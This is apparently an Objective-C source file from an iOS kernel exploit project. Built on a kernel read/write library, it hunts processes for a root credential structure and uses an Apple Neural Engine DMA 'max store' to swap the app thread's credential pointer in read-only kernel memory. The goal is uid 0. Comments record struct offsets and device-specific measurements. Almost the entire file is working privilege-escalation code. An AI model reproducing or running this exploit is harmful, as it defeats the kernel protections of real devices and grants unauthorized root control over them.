#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <mach/mach.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <stdio.h>
#import <dispatch/dispatch.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %{public}@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (ANE max store: thread_ro tro_cred swap to a higher root ucred)

// iOS 27 keeps ucred, proc_ro and thread_ro in SPTM read-only zones; ordinary
// kernel stores (including the socket carrier) cannot write them. Two ANE
// store templates were measured on this iPhone15,3 / 24A446 (ANE subtype 6,
// redirect geometry):
//   max  template: *addr = max(*addr, value)  (0 -> pattern ok; all-ones stays)
//   zero template: stores programHandle + 2   (0x1e7a -> 0x1e7c, ...), not 0
// Only the monotonic max store is usable, so this build tests the decisive
// question: can an ANE DMA store reach an SPTM read-only page?
// thread_ro->tro_cred (+0x8) holds our uid-501 ucred. A validated uid-0 ucred
// with a numerically larger address is located across pid 1..256 and
// max-written into tro_cred (and tro_realcred). If the store lands, the next
// getuid()/geteuid() return 0.

static BOOL RootReadBytes(uint64_t address, void* output, size_t size) {
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static uint64_t RootU64(const uint8_t* bytes, size_t off) {
    uint64_t value = 0;
    memcpy(&value, bytes + off, sizeof(value));
    return value;
}

static uint32_t RootU32(const uint8_t* bytes, size_t off) {
    uint32_t value = 0;
    memcpy(&value, bytes + off, sizeof(value));
    return value;
}

static NSString* RootHex(const uint8_t* bytes, size_t length) {
    NSMutableString* text = [NSMutableString stringWithCapacity:length * 2];
    for (size_t i = 0; i < length; ++i) [text appendFormat:@"%02x", bytes[i]];
    return text;
}

// struct ucred (XNU 27):
//   +0x00 struct ucred_rw *cr_rw  (backref: cr_rw->crw_cred == cred)
//   +0x10 u_long cr_ref
//   +0x18 uid_t cr_uid, cr_ruid, cr_svuid
//   +0x24 u_short cr_ngroups, __cr_padding
//   +0x28 gid_t cr_groups[NGROUPS=16]
//   +0x68 gid_t cr_rgid, cr_svgid
//   +0x78 struct label *cr_label
static BOOL RootValidateCred(uint64_t address, uid_t expectedUid, BOOL requireBackref, uint64_t* rwOut) {
    uint8_t b[0x80];
    if (!RootReadBytes(address, b, sizeof(b))) return NO;
    uint64_t ref = RootU64(b, 0x10);
    if (ref == 0 || ref >= 0x00ffffffULL) return NO;
    if (RootU32(b, 0x18) != (uint32_t)expectedUid ||
        RootU32(b, 0x1c) != (uint32_t)expectedUid ||
        RootU32(b, 0x20) != (uint32_t)expectedUid) return NO;
    uint16_t ngroups = 0;
    memcpy(&ngroups, b + 0x24, sizeof(ngroups));
    if (ngroups > 16) return NO;
    uint64_t rw = RCDemoPointerForAccess(RootU64(b, 0x00));
    if (rw && !RCDemoKernelPointer(rw)) rw = 0;
    uint64_t backref = 0;
    BOOL hasBackref = rw && RootReadBytes(rw + 0x08, &backref, sizeof(backref)) && backref == address;
    if (requireBackref && !hasBackref) return NO;
    uint64_t label = RootU64(b, 0x78);
    if (label && !RCDemoKernelPointer(RCDemoPointerForAccess(label))) return NO;
    if (rwOut) *rwOut = rw;
    return YES;
}

// Returns the validated uid-0 ucred with the highest address above `floor`
// that is referenced from any proc_ro in pid 1..256. The ANE max store only
// raises a word, so the replacement pointer must be numerically larger.
static BOOL RootFindHigherRootCred(uint64_t floor, BOOL requireBackref, uint64_t* credOut, pid_t* pidOut, uint32_t* slotOut) {
    uint64_t best = 0;
    pid_t bestPid = 0;
    uint32_t bestSlot = 0;
    uint8_t bytes[0x100];
    for (pid_t pid = 1; pid <= 256; ++pid) {
        uint64_t proc = 0, procRO = 0;
        if (!RCDemoResolveProcByPID(pid, &proc)) continue;
        if (!RCDemoReadPointer(proc + RCProcROOffset, &procRO) || !procRO) continue;
        if (!RootReadBytes(procRO, bytes, sizeof(bytes))) continue;
        for (size_t off = 0; off + 8 <= sizeof(bytes); off += 8) {
            uint64_t candidate = RCDemoPointerForAccess(RootU64(bytes, off));
            if (!candidate || !RCDemoKernelPointer(candidate)) continue;
            if (candidate <= floor || candidate <= best) continue;
            if (!RootValidateCred(candidate, 0, requireBackref, NULL)) continue;
            best = candidate;
            bestPid = pid;
            bestSlot = (uint32_t)off;
        }
    }
    if (!best) return NO;
    if (credOut) *credOut = best;
    if (pidOut) *pidOut = bestPid;
    if (slotOut) *slotOut = bestSlot;
    return YES;
}

void RootRun(void (^log)(NSString*), void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    void (^emit)(NSString*) = [^(NSString* line) {
        NSLog(@"[Root] %{public}@", line);
        if (log) log(line);
    } copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      emit(@"start: ANE max-store tro_cred swap");
      int status = krw_init(^(NSString* line) { emit(line); });
      if (status != KRWStatusOK) {
          emit([NSString stringWithFormat:@"krw_init failed (%d): %@", status, krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      KRWKernelLayout kernelLayout = {0};
      if (krw_resolved_layout(&kernelLayout) != KRWStatusOK) {
          emit(@"resolved layout unavailable");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t scratch = kernelLayout.scratchBase + info.kernelSlide;
      emit([NSString stringWithFormat:@"krw ready slide=%#llx scratch=%#llx", info.kernelSlide, scratch]);
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          emit([NSString stringWithFormat:@"layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      const RCDemoLayout* layout = RCDemoCurrentLayout();
      emit([NSString stringWithFormat:@"layout ok vaBits=%u thread_t_tro=%#x", layout ? layout->kernel_va_bits : 0u, layout ? layout->thread_t_tro : 0u]);

      pid_t pid = getpid();
      uid_t uid = getuid();
      gid_t gid = getgid();
      uint64_t proc = 0, task = 0, mainThread = 0, mainThreadRO = 0;
      uint32_t ctid = 0;
      if (!RCDemoResolveProcByPID(pid, &proc) || !RCDemoResolveTaskForProc(proc, &task, &mainThread, &mainThreadRO, &ctid)) {
          emit(@"proc/task/thread resolution failed");
          krw_deinit();
          finish(NO);
          return;
      }
      // Resolve the calling worker thread's own kobject: getuid() below runs
      // on this thread, so its thread_ro is the one that must be changed.
      mach_port_t selfPort = mach_thread_self();
      uint64_t thread = 0, threadRO = 0;
      if (!RCDemoResolvePortKobject(task, selfPort, &thread) || !thread || !RCDemoKernelPointer(thread)) {
          emit([NSString stringWithFormat:@"current thread kobject resolution failed (port=%#x)", selfPort]);
          krw_deinit();
          finish(NO);
          return;
      }
      uint32_t t_roFieldOff = layout ? layout->thread_t_tro : 0;
      if (!t_roFieldOff || !RootReadBytes(thread + t_roFieldOff, &threadRO, sizeof(threadRO)) || !threadRO || !RCDemoKernelPointer(threadRO)) {
          emit(@"current thread t_ro read failed");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t procRO = 0;
      RCDemoReadPointer(proc + RCProcROOffset, &procRO);
      emit([NSString stringWithFormat:@"pid=%d uid=%d gid=%d selfThread=%#llx threadRO=%#llx", pid, uid, gid, thread, threadRO]);

      // Locate our own ucred through the thread_ro dump: tro_cred at +0x8.
      uint8_t tro[0xc0];
      if (!RootReadBytes(threadRO, tro, sizeof(tro))) {
          emit(@"thread_ro unreadable");
          krw_deinit();
          finish(NO);
          return;
      }
      uint64_t ownCred = 0;
      uint32_t ownSlot = 0;
      for (size_t off = 0; off + 8 <= sizeof(tro); off += 8) {
          uint64_t candidate = RCDemoPointerForAccess(RootU64(tro, off));
          if (!candidate || !RCDemoKernelPointer(candidate)) continue;
          if (!RootValidateCred(candidate, uid, YES, NULL)) continue;
          ownCred = candidate;
          ownSlot = (uint32_t)off;
          break;
      }
      if (!ownCred) {
          emit([NSString stringWithFormat:@"own ucred not found in thread_ro dump=%@", RootHex(tro, 0x60)]);
          krw_deinit();
          finish(NO);
          return;
      }
      emit([NSString stringWithFormat:@"own cred=%#llx slot=%#x", ownCred, ownSlot]);

      uint64_t higherRoot = 0;
      uint32_t higherSlot = 0;
      pid_t higherPid = 0;
      BOOL haveHigher = RootFindHigherRootCred(ownCred, YES, &higherRoot, &higherPid, &higherSlot);
      if (!haveHigher) haveHigher = RootFindHigherRootCred(ownCred, NO, &higherRoot, &higherPid, &higherSlot);
      if (!haveHigher) {
          emit([NSString stringWithFormat:@"no uid-0 ucred above own cred %#llx in pid 1..256", ownCred]);
          krw_deinit();
          finish(NO);
          return;
      }
      emit([NSString stringWithFormat:@"swap target tro_cred=%#llx -> root cred=%#llx pid=%d slot=%#x", ownCred, higherRoot, higherPid, higherSlot]);

      // tro_cred = thread_ro + 0x8; tro_realcred = +0x10 (both point to own cred).
      uint64_t troCredAddr = threadRO + (ownSlot ? ownSlot : 0x8);
      uint64_t troRealAddr = troCredAddr + 8;
      uint64_t realBefore = 0;
      RootReadBytes(troRealAddr, &realBefore, 8);
      int swapStatus = krw_kmax64_ane(troCredAddr, higherRoot);
      NSString* swapErr = swapStatus == KRWStatusOK ? @"" : krw_last_error();
      uint64_t troAfter = 0;
      RootReadBytes(troCredAddr, &troAfter, 8);
      emit([NSString stringWithFormat:@"max tro_cred st=%d err=%@ after=%#llx", swapStatus, swapErr, troAfter]);
      if (swapStatus != KRWStatusOK || troAfter != higherRoot) {
          emit(@"ANE max store did not reach the SPTM read-only thread_ro page");
          krw_deinit();
          finish(NO);
          return;
      }
      if (realBefore == ownCred) {
          int realStatus = krw_kmax64_ane(troRealAddr, higherRoot);
          uint64_t realAfter = 0;
          RootReadBytes(troRealAddr, &realAfter, 8);
          emit([NSString stringWithFormat:@"max tro_realcred st=%d after=%#llx", realStatus, realAfter]);
      }
      uid_t finalUid = getuid(), finalEuid = geteuid();
      gid_t finalGid = getgid(), finalEgid = getegid();
      emit([NSString stringWithFormat:@"after swap uid=%d euid=%d gid=%d egid=%d", finalUid, finalEuid, finalGid, finalEgid]);
      int rootAccess = access("/private/var/root", R_OK | X_OK);
      emit([NSString stringWithFormat:@"access(/private/var/root)=%d errno=%d", rootAccess, errno]);
      BOOL passed = (finalUid == 0 && finalEuid == 0);
      emit(passed ? @"ROOT OK: tro_cred max-swapped to a root ucred" : @"ROOT FAILED: uid not 0 after swap");
      krw_deinit();
      finish(passed);
    });
}
